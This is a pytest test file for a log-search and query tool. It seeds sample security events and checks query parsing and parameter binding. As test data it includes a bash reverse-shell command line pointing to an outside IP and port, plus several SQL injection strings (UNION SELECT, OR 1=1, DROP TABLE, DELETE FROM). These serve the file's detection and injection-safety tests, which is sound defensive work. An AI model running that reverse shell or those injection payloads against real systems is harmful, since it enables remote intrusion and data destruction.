import pytest

from nightwatch.query import QueryError, compile_query
from nightwatch.schema import make_event, parse_iso
from nightwatch.storage import Store


@pytest.fixture
def store():
    s = Store(":memory:")
    t = parse_iso("2026-12-06T10:00:00Z")
    s.insert_events([
        make_event(t, "syslog", "authentication", "ssh_login", "failure", message="Failed password for root",
                   source__ip="203.0.113.45", user__name="root", host__name="web01"),
        make_event(t, "syslog", "authentication", "ssh_login", "success", message="Accepted password for deploy",
                   source__ip="203.0.113.45", user__name="deploy", host__name="web01"),
        make_event(t, "syslog", "authentication", "ssh_login", "success", message="Accepted publickey for jnovak",
                   source__ip="10.0.1.5", user__name="jnovak", host__name="db01"),
        make_event(t, "web", "web", "http_request", "failure", url__query="id=1' UNION SELECT 1",
                   http__response__status_code=500, source__ip="198.51.100.77", host__name="web01"),
        make_event(t, "auditd", "process", "process_started", "success",
                   process__command_line="bash -i >& /dev/tcp/198.51.100.23/4444 0>&1", host__name="web01"),
    ])
    return s


def search(store, q):
    where, params = compile_query(q)
    rows, total = store.search_events(where, params)
    return total


@pytest.mark.parametrize("q,expected", [
    ("", 5),
    ("event.action:ssh_login", 3),
    ("event.action:ssh_login event.outcome:success", 2),
    ("event.action:ssh_login AND NOT source.ip:10.0.0.0/8 AND event.outcome:success", 1),
    ("user.name:ROOT", 1),                                   # case-insensitive
    ("url.query:*union*select*", 1),                          # wildcard on a JSON field
    ("http.response.status_code>=500", 1),
    ("http.response.status_code:500", 1),
    ("process.command_line:*/dev/tcp/*", 1),
    ("host.name:web01 (event.outcome:failure OR log.source:auditd)", 3),
    ("-host.name:web01", 1),
    ('"Accepted publickey"', 1),                              # free text
    ("url.query:*", 1),                                       # exists
    ("user.name!=root event.action:ssh_login", 2),
])
def test_queries(store, q, expected):
    assert search(store, q) == expected


@pytest.mark.parametrize("q", ["source.ip:", "(event.action:x", "a>b", 'user.name:"unterminated'])
def test_invalid_queries(q):
    with pytest.raises(QueryError):
        compile_query(q)


def test_injection_payloads_are_parameterised(store):
    # Everything the user types must end up as a bound parameter, never as SQL text.
    for payload in ["user.name:x' OR 1=1--", 'user.name:"x\') OR 1=1; DROP TABLE events;--"',
                    "\"'; DELETE FROM events; --\""]:
        where, params = compile_query(payload)
        assert "DROP" not in where and "DELETE" not in where and "1=1" not in where
        search(store, payload)
    assert search(store, "") == 5  # nothing was deleted
